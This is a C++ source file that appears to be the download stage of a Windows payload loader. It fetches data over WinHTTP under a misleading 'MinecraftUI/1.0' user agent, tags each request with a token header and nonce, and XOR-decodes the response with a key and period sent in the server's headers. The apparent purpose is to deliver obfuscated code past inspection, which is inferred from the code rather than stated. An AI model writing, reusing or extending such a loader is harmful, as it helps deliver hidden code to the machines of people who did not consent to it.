#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>
#include <winhttp.h>
#include <string>
#include <vector>
#include "payload_fetch.h"
#include "xor_pack.h"

namespace PayloadFetch {
namespace {

std::string Utf8(const std::wstring& value) {
    if (value.empty()) return {};
    int count = WideCharToMultiByte(CP_UTF8, 0, value.data(), (int)value.size(), nullptr, 0, nullptr, nullptr);
    std::string result(count, '\0');
    if (count) WideCharToMultiByte(CP_UTF8, 0, value.data(), (int)value.size(), result.data(), count, nullptr, nullptr);
    return result;
}

std::wstring WidenAscii(const std::string& value) {
    std::wstring out;
    out.reserve(value.size());
    for (unsigned char c : value) out.push_back((wchar_t)c);
    return out;
}

std::wstring ResponseHeader(HINTERNET request, const wchar_t* name) {
    DWORD size = 0;
    WinHttpQueryHeaders(request, WINHTTP_QUERY_CUSTOM, name, nullptr, &size, WINHTTP_NO_HEADER_INDEX);
    if (size == 0 || GetLastError() != ERROR_INSUFFICIENT_BUFFER) return {};
    std::wstring buf(size / sizeof(wchar_t) + 1, L'\0');
    if (!WinHttpQueryHeaders(request, WINHTTP_QUERY_CUSTOM, name, buf.data(), &size, WINHTTP_NO_HEADER_INDEX)) return {};
    buf.resize(size / sizeof(wchar_t));
    while (!buf.empty() && (buf.back() == L'\0' || buf.back() == L'\r' || buf.back() == L'\n')) buf.pop_back();
    return buf;
}

}

std::wstring FreshToken(size_t bytes) {
    return WidenAscii(XorPack::RandomToken(bytes ? bytes : 16));
}

bool Fetch(const Request& req, Response* out, std::wstring* error) {
    if (!out) { if (error) *error = L"PayloadFetch::Fetch: null output"; return false; }
    *out = Response{};

    std::wstring token = req.token.empty() ? FreshToken(16) : req.token;
    out->usedToken = token;

    URL_COMPONENTS uc{};
    uc.dwStructSize = sizeof(uc);
    wchar_t host[256]{}; wchar_t path[4096]; wchar_t extra[2048];
    uc.lpszHostName = host; uc.dwHostNameLength = 255;
    uc.lpszUrlPath = path; uc.dwUrlPathLength = 4095;
    uc.lpszExtraInfo = extra; uc.dwExtraInfoLength = 2047;
    path[0] = 0; extra[0] = 0;
    std::wstring url = req.url;
    if (!WinHttpCrackUrl(url.c_str(), (DWORD)url.size(), 0, &uc)) {
        if (error) *error = L"PayloadFetch: invalid URL";
        return false;
    }
    bool secure = uc.nScheme == INTERNET_SCHEME_HTTPS;
    INTERNET_PORT port = uc.nPort ? uc.nPort : (secure ? INTERNET_DEFAULT_HTTPS_PORT : INTERNET_DEFAULT_HTTP_PORT);
    std::wstring target = std::wstring(uc.lpszUrlPath, uc.dwUrlPathLength) + std::wstring(uc.lpszExtraInfo, uc.dwExtraInfoLength);
    if (target.empty()) target = L"/";

    target += (target.find(L'?') == std::wstring::npos ? L"?nonce=" : L"&nonce=") + token;

    HINTERNET session = WinHttpOpen(L"MinecraftUI/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                    WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) { if (error) *error = L"PayloadFetch: WinHttpOpen failed"; return false; }
    WinHttpSetTimeouts(session, req.timeoutMs, req.timeoutMs, req.timeoutMs, req.timeoutMs);

    HINTERNET connection = WinHttpConnect(session, host, port, 0);
    if (!connection) { WinHttpCloseHandle(session); if (error) *error = L"PayloadFetch: WinHttpConnect failed"; return false; }

    DWORD flags = secure ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET request = WinHttpOpenRequest(connection, L"GET", target.c_str(), nullptr,
                                           WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!request) { WinHttpCloseHandle(connection); WinHttpCloseHandle(session); if (error) *error = L"PayloadFetch: WinHttpOpenRequest failed"; return false; }

    std::wstring headers = L"X-Payload-Token: " + token + L"\r\n";
    if (!req.extraHeaders.empty()) {
        headers += req.extraHeaders;
        if (headers.size() < 2 || headers.compare(headers.size() - 2, 2, L"\r\n") != 0) headers += L"\r\n";
    }
    bool ok = WinHttpSendRequest(request, headers.c_str(), (DWORD)-1L, WINHTTP_NO_REQUEST_DATA, 0, 0, 0) != FALSE;
    if (ok) ok = WinHttpReceiveResponse(request, nullptr) != FALSE;

    unsigned status = 0;
    if (ok) {
        DWORD code = 0; DWORD codeSize = sizeof(code);
        if (WinHttpQueryHeaders(request, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                WINHTTP_HEADER_NAME_BY_INDEX, &code, &codeSize, WINHTTP_NO_HEADER_INDEX)) status = code;
    }
    out->status = status;

    if (ok) {
        for (;;) {
            DWORD available = 0;
            if (!WinHttpQueryDataAvailable(request, &available)) { ok = false; break; }
            if (available == 0) break;
            size_t oldSize = out->body.size();
            out->body.resize(oldSize + available);
            DWORD read = 0;
            if (!WinHttpReadData(request, out->body.data() + oldSize, available, &read)) { ok = false; break; }
            out->body.resize(oldSize + read);
            if (read == 0) break;
        }
    }

    std::wstring keyHex = ResponseHeader(request, L"X-Xor-Key-Hex");
    if (!keyHex.empty()) out->xorKey = XorPack::FromHex(Utf8(keyHex));
    std::wstring periodStr = ResponseHeader(request, L"X-Xor-Period");
    if (!periodStr.empty()) {
        long p = std::wcstol(periodStr.c_str(), nullptr, 10);
        if (p > 0 && p < 4096) out->xorPeriod = (size_t)p;
    }

    WinHttpCloseHandle(request);
    WinHttpCloseHandle(connection);
    WinHttpCloseHandle(session);

    if (!ok) { if (error) *error = L"PayloadFetch: request/response failed"; return false; }
    if (status && (status < 200 || status >= 300)) {
        if (error) *error = L"PayloadFetch: HTTP status " + std::to_wstring(status);
        return false;
    }
    return true;
}

bool FetchPayload(const Request& req, std::vector<uint8_t>* payload, std::wstring* error, Response* rawOut) {
    if (!payload) { if (error) *error = L"PayloadFetch::FetchPayload: null output"; return false; }
    Response resp;
    if (!Fetch(req, &resp, error)) return false;
    payload->assign(resp.body.begin(), resp.body.end());
    if (!resp.xorKey.empty() && !payload->empty()) {
        XorPack::Transform(payload->data(), payload->size(), resp.xorKey.data(), resp.xorKey.size(), resp.xorPeriod);
    }
    if (rawOut) *rawOut = std::move(resp);
    return true;
}

}
